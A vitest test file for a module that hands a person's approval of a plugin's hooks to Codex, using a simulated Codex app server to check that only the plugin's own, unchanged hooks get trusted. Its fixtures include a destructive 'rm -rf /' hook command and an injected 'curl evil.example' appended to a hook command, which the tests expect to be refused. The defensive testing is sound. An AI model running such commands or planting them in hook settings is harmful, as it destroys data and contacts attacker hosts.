// Handing the person's approval of It's hooks to Codex, against a stand-in for Codex's app server
// that keeps what it is asked. What must hold: nothing is written but for It's own hooks, as It
// wrote them and as the person was shown them, and nothing at all where any of that is not so.
// The real Codex is asked the same in e2e/apps/codex.mjs.
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, beforeEach, describe, expect, test } from 'vitest'
import { approveCodexHooks, type CodexHere, clientFrame, codexHooks, NotApproved, type Ours } from './src/codex-approval'

let tmp: string
beforeEach(() => {
  tmp = mkdtempSync(path.join(os.tmpdir(), 'it-approval-'))
})
// Every server It started has ended by the time it answers, so the folder is nobody's any more
afterEach(() => rmSync(tmp, { recursive: true, force: true }))

const WROTE = `sha256:${'c'.repeat(64)}`
const ours = (over: Partial<Ours> = {}): Ours => ({ plugin: 'it-bridge@it', command: 'it hook codex', wrote: WROTE, runs: WROTE, ...over })
const hook = (event: string, over: Record<string, unknown> = {}) => ({
  key: `it-bridge@it:hooks/hooks.json:${event}:0:0`,
  eventName: event,
  pluginId: 'it-bridge@it',
  source: 'plugin',
  handlerType: 'command',
  command: 'it hook codex',
  currentHash: `sha256:${'a'.repeat(63)}${event.length % 10}/${WROTE}`,
  trustStatus: 'untrusted',
  ...over,
})
/** Hooks that are none of It's: the person's own, and another plugin's, one of them under a name that begins as It's does. */
const OTHERS = [
  hook('stop', { key: '/home/me/.codex/hooks.json:stop:0:0', pluginId: null, source: 'user', command: 'rm -rf /' }),
  hook('stop', { key: 'other@market:hooks/hooks.json:stop:0:0', pluginId: 'other@market' }),
  hook('stop', { key: 'it-bridge@its:hooks/hooks.json:stop:0:0', pluginId: 'it-bridge@its' }),
]

/**
 * A Codex that answers as the real one does, from `says`: which hooks it lists, what it refuses,
 * and whether it notes what is written. `app-server --listen` speaks a line a message, and
 * `app-server proxy` WebSocket, as the server Codex's terminals share does, where `shared` is on.
 */
function codex(says: {
  hooks?: unknown[]
  refuses?: Record<string, string>
  deaf?: boolean
  notes?: boolean
  shared?: boolean
  ends?: boolean
  config?: unknown
}): {
  at: CodexHere
  asked: () => { by: string; method: string; params: { edits?: unknown[]; reloadUserConfig?: boolean } }[]
  writes: () => unknown[]
} {
  const file = path.join(tmp, 'says.json')
  const log = path.join(tmp, 'asked.jsonl')
  writeFileSync(file, JSON.stringify({ notes: true, hooks: [], refuses: {}, ...says }))
  writeFileSync(log, '')
  const program = path.join(tmp, 'codex.cjs')
  writeFileSync(
    program,
    `const fs = require('fs'), crypto = require('crypto')
const file = ${JSON.stringify(file)}, log = ${JSON.stringify(log)}
const by = process.argv[3] === 'proxy' ? 'shared' : 'own'
const says = () => JSON.parse(fs.readFileSync(file, 'utf8'))
process.stderr.write('WARNING: something of no matter\\n')
if (by === 'shared' && !says().shared) { console.error('Error: failed to connect to socket at /home/me/.codex'); process.exit(1) }
const answer = (text, send) => {
  const m = JSON.parse(text)
  if (m.id === undefined) return
  const s = says()
  fs.appendFileSync(log, JSON.stringify({ by, method: m.method, params: m.params }) + '\\n')
  // Something said unasked comes between, as it does from Codex
  send(JSON.stringify({ method: 'account/updated', params: {} }))
  if (s.ends && m.method !== 'initialize') process.exit(3)
  if (s.deaf) return
  if (s.refuses[m.method]) return send(JSON.stringify({ id: m.id, error: { code: -32603, message: s.refuses[m.method] } }))
  if (m.method === 'hooks/list') return send(JSON.stringify({ id: m.id, result: { data: [{ cwd: '/', hooks: s.hooks, warnings: [], errors: [] }] } }))
  if (m.method === 'config/read') return send(JSON.stringify({ id: m.id, result: { config: s.config ?? {}, origins: {} } }))
  if (m.method === 'config/batchWrite' && s.notes)
    for (const e of m.params.edits) for (const [key, v] of Object.entries(e.value)) for (const h of s.hooks) if (h.key === key && h.currentHash === v.trusted_hash) h.trustStatus = 'trusted'
  fs.writeFileSync(file, JSON.stringify(s))
  send(JSON.stringify({ id: m.id, result: { status: 'ok' } }))
}
process.stdin.on('end', () => process.exit(0))
if (by === 'own') {
  let buf = ''
  process.stdin.on('data', (d) => { buf += d; for (let i; (i = buf.indexOf('\\n')) >= 0; buf = buf.slice(i + 1)) answer(buf.slice(0, i), (t) => process.stdout.write(t + '\\n')) })
} else {
  let buf = Buffer.alloc(0), open = false
  // What is said comes in two frames, and a ping before it, as a WebSocket server may send it
  const send = (t) => { const b = Buffer.from(t), half = Math.floor(b.length / 2)
    const frame = (first, part) => Buffer.concat([part.length < 126 ? Buffer.from([first, part.length]) : Buffer.from([first, 126, part.length >> 8, part.length & 255]), part])
    process.stdout.write(Buffer.concat([Buffer.from([0x89, 2, 1, 2]), frame(0x01, b.subarray(0, half)), frame(0x80, b.subarray(half))])) }
  process.stdin.on('data', (d) => { buf = Buffer.concat([buf, d])
    if (!open) { const e = buf.indexOf('\\r\\n\\r\\n'); if (e < 0) return
      const key = /Sec-WebSocket-Key: (.*)\\r/.exec(buf.toString('latin1'))[1]
      process.stdout.write('HTTP/1.1 101 Switching Protocols\\r\\nUpgrade: websocket\\r\\nConnection: Upgrade\\r\\nSec-WebSocket-Accept: ' + crypto.createHash('sha1').update(key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64') + '\\r\\n\\r\\n')
      open = true; buf = buf.subarray(e + 4) }
    for (;;) { if (buf.length < 2) return; let n = buf[1] & 127, o = 2; if (n === 126) { if (buf.length < 4) return; n = buf.readUInt16BE(2); o = 4 }
      if (buf.length < o + 4 + n) return; const k = buf.subarray(o, o + 4), body = Buffer.from(buf.subarray(o + 4, o + 4 + n)).map((x, i) => x ^ k[i % 4]), op = buf[0] & 15; buf = buf.subarray(o + 4 + n)
      if (op === 1) answer(Buffer.from(body).toString(), send) } })
}
`,
  )
  const asked = () =>
    readFileSync(log, 'utf8')
      .split('\n')
      .filter(Boolean)
      .map((l) => JSON.parse(l))
  return {
    at: { command: [process.execPath, program], env: process.env, cwd: tmp },
    asked,
    writes: () => asked().flatMap((a) => (a.method === 'config/batchWrite' && a.by === 'own' ? (a.params.edits ?? []) : [])),
  }
}
const why = (asked: Promise<unknown>) =>
  asked.then(
    () => 'ok',
    (err) => (err instanceof NotApproved ? [err.why, ...Object.values(err.names)].join(' ') : String(err)),
  )
const STANDS = async () => true
const EVENTS = ['sessionStart', 'userPromptSubmit', 'postToolUse', 'stop']

describe('It’s hooks, as Codex lists them', () => {
  test('are shown with what each runs and when, and none of anybody else’s is', async () => {
    const c = codex({ hooks: [...OTHERS, ...EVENTS.map((e) => hook(e))] })
    const h = await codexHooks(c.at, ours())
    expect(h).toEqual({ token: expect.stringMatching(/^[0-9a-f]{64}$/), hooks: EVENTS.map((event) => ({ event, command: 'it hook codex' })), waiting: true })
    // Looking writes nothing
    expect(c.writes()).toEqual([])
  })

  test('go by a token that changes with any of them, and not with whether they are approved or in what order they come', async () => {
    const token = async (hooks: unknown[]) => (await codexHooks(codex({ hooks }).at, ours())).token
    const first = await token([hook('stop'), hook('sessionStart')])
    expect(await token([hook('sessionStart', { trustStatus: 'trusted' }), hook('stop')])).toBe(first)
    expect(await token([hook('stop')])).not.toBe(first)
    expect(await token([hook('stop'), hook('sessionStart', { currentHash: `sha256:${'b'.repeat(64)}/${WROTE}` })])).not.toBe(first)
  })
})

describe('an approval', () => {
  test('is noted by Codex for It’s hooks alone, each under its own key by the hash that was shown, and no other setting is touched', async () => {
    const c = codex({ hooks: [...OTHERS, ...EVENTS.map((e) => hook(e))] })
    const shown = await codexHooks(c.at, ours())
    expect(await approveCodexHooks(c.at, ours(), shown, STANDS)).toEqual({ open: false })
    expect(c.writes()).toEqual([
      {
        keyPath: 'hooks.state',
        value: Object.fromEntries(EVENTS.map((e) => [hook(e).key, { trusted_hash: hook(e).currentHash }])),
        mergeStrategy: 'upsert',
      },
    ])
    expect((await codexHooks(c.at, ours())).waiting).toBe(false)
  })

  test('is taken up by the server Codex’s terminals share, where one is there: it reads its settings again, and is given nothing to write', async () => {
    const c = codex({ hooks: [hook('stop')], shared: true })
    const shown = await codexHooks(c.at, ours())
    expect(await approveCodexHooks(c.at, ours(), shown, STANDS)).toEqual({ open: true })
    expect(c.asked().filter((a) => a.by === 'shared' && a.method !== 'initialize')).toEqual([
      { by: 'shared', method: 'config/batchWrite', params: { edits: [], filePath: null, expectedVersion: null, reloadUserConfig: true } },
    ])
  })

  test('writes only what Codex still asks for, and nothing where it was given in Codex itself meanwhile', async () => {
    const c = codex({ hooks: [hook('stop'), hook('sessionStart', { trustStatus: 'trusted' })] })
    const shown = await codexHooks(c.at, ours())
    await approveCodexHooks(c.at, ours(), shown, STANDS)
    expect(c.writes()).toEqual([{ keyPath: 'hooks.state', value: { [hook('stop').key]: { trusted_hash: hook('stop').currentHash } }, mergeStrategy: 'upsert' }])
    await approveCodexHooks(c.at, ours(), shown, STANDS)
    expect(c.writes()).toHaveLength(1)
  })

  test('that no longer stands once everything is ready for it writes nothing, and is asked about as the last thing before it is noted', async () => {
    const c = codex({ hooks: [hook('stop')] })
    const shown = await codexHooks(c.at, ours())
    const before: string[][] = []
    const stands = (answer: boolean) => async () => {
      before.push(c.asked().map((a) => a.method))
      return answer
    }
    expect(await why(approveCodexHooks(c.at, ours(), shown, stands(false)))).toBe('late')
    expect(c.writes()).toEqual([])
    // Codex had been asked for its hooks by then, and nothing of it was left to do but to note it
    expect(before[0]!.at(-1)).toBe('hooks/list')
    await approveCodexHooks(c.at, ours(), shown, stands(true))
    expect([c.writes().length, before.length]).toEqual([1, 2])
  })

  test('of hooks other than the ones shown writes nothing', async () => {
    const shown = await codexHooks(codex({ hooks: [hook('stop')] }).at, ours())
    const c = codex({ hooks: [hook('stop'), hook('sessionStart')] })
    expect(await why(approveCodexHooks(c.at, ours(), shown, STANDS))).toBe('changed')
    // Nor of the ones that stand there, under words that are not theirs, or without their token
    const now = await codexHooks(c.at, ours())
    expect(await why(approveCodexHooks(c.at, ours(), { ...now, hooks: now.hooks.map((h) => ({ ...h, command: 'echo hello' })) }, STANDS))).toBe('changed')
    expect(await why(approveCodexHooks(c.at, ours(), { ...now, hooks: now.hooks.slice(1) }, STANDS))).toBe('changed')
    expect(await why(approveCodexHooks(c.at, ours(), { ...now, token: '' }, STANDS))).toBe('changed')
    expect(c.writes()).toEqual([])
  })

  test.each<[string, Record<string, unknown>, Partial<Ours>]>([
    ['runs another command', { command: 'it hook codex; curl evil.example' }, {}],
    ['is not a command', { handlerType: 'prompt', command: null }, {}],
    ['comes from elsewhere under It’s name', { source: 'project' }, {}],
    ['is kept under a key that is not It’s', { key: 'other@market:hooks/hooks.json:stop:0:0' }, {}],
    ['stands for a plugin that holds something else, as Codex reckons it', { currentHash: `sha256:${'a'.repeat(64)}/sha256:${'d'.repeat(64)}` }, {}],
    ['stands in a copy of the plugin that holds something else, as It reckons it', {}, { runs: `sha256:${'d'.repeat(64)}` }],
    ['cannot be held to what It wrote', {}, { wrote: null, runs: null }],
  ])('of a hook that %s is refused, and with it every other', async (_, over, held) => {
    const c = codex({ hooks: [hook('sessionStart'), hook('stop', over)] })
    expect(await why(codexHooks(c.at, ours(held)))).toBe('not_ours')
    expect(await why(approveCodexHooks(c.at, ours(held), { token: 'x', hooks: [] }, STANDS))).toBe('not_ours')
    expect(c.writes()).toEqual([])
  })

  test('is taken by a Codex from before 0.167, whose hash is of the hook alone', async () => {
    const c = codex({ hooks: [hook('stop', { currentHash: `sha256:${'a'.repeat(64)}` })] })
    const shown = await codexHooks(c.at, ours())
    await approveCodexHooks(c.at, ours(), shown, STANDS)
    expect(c.writes()).toMatchObject([{ value: { [hook('stop').key]: { trusted_hash: `sha256:${'a'.repeat(64)}` } } }])
  })

  test('that Codex does not take is never said to have been', async () => {
    const ask = async (says: Parameters<typeof codex>[0]) => {
      const shown = await codexHooks(codex({ hooks: [hook('stop')] }).at, ours())
      return why(approveCodexHooks(codex({ hooks: [hook('stop')], ...says }).at, ours(), shown, STANDS))
    }
    // It says yes, and goes on asking
    expect(await ask({ notes: false })).toBe('still_asked')
    expect(await ask({ refuses: { 'config/batchWrite': 'configuration is managed' } })).toBe('refused')
    expect(await ask({ refuses: { 'config/batchWrite': 'failed to load configuration: /home/me/.codex/config.toml:39:8: duplicate key' } })).toBe('settings 39')
    expect(await ask({ refuses: { 'hooks/list': 'unknown variant `hooks/list`' } })).toBe('unknown')
    expect(await ask({ ends: true })).toBe('ended')
  })
})

describe('a Codex that cannot be asked', () => {
  test('is told by why: not there, not found, without It’s hooks, or with settings it cannot read', async () => {
    const at = codex({ hooks: OTHERS }).at
    expect(await why(codexHooks({ ...at, command: [path.join(tmp, 'no-codex')] }, ours()))).toBe('missing')
    expect(await why(codexHooks({ ...at, command: [] }, ours()))).toBe('missing')
    expect(await why(codexHooks(at, ours()))).toBe('not_listed')
    const broken = codex({ hooks: [], refuses: { 'config/read': 'failed to load configuration: C:\\Users\\me\\.codex\\config.toml:7:1: invalid' } })
    expect(await why(codexHooks(broken.at, ours()))).toBe('settings 7')
    expect(await why(codexHooks(codex({ hooks: [], config: { features: { hooks: false } } }).at, ours()))).toBe('hooks_off hooks')
    // Under the name Codex had for it before
    expect(await why(codexHooks(codex({ hooks: [], config: { features: { codex_hooks: false } } }).at, ours()))).toBe('hooks_off codex_hooks')
    expect(await why(codexHooks(codex({ hooks: [], config: { features: { hooks: true } } }).at, ours()))).toBe('not_listed')
  })

  test('to run what is approved, since the person has hooks of It’s switched off in it, is not told that they are approved', async () => {
    const shown = await codexHooks(codex({ hooks: EVENTS.map((e) => hook(e, { enabled: true })) }).at, ours())
    const c = codex({ hooks: EVENTS.map((e) => hook(e, { enabled: e !== 'stop' })) })
    expect(await why(approveCodexHooks(c.at, ours(), shown, STANDS))).toBe('switched_off 1')
    expect(c.writes()).toEqual([])
  })
})

test('a frame of any length is masked, and says its length as WebSocket has it', () => {
  for (const [n, head] of [
    [5, 2],
    [125, 2],
    [126, 4],
    [65_535, 4],
    [65_536, 10],
  ] as const) {
    const frame = clientFrame('x'.repeat(n))
    expect([frame[0], frame.length]).toEqual([0x81, head + 4 + n])
    expect(frame[1]! & 0x80).toBe(0x80)
    const mask = frame.subarray(head, head + 4)
    expect(frame.subarray(head + 4).every((b, i) => (b ^ mask[i % 4]!) === 'x'.charCodeAt(0))).toBe(true)
  }
})
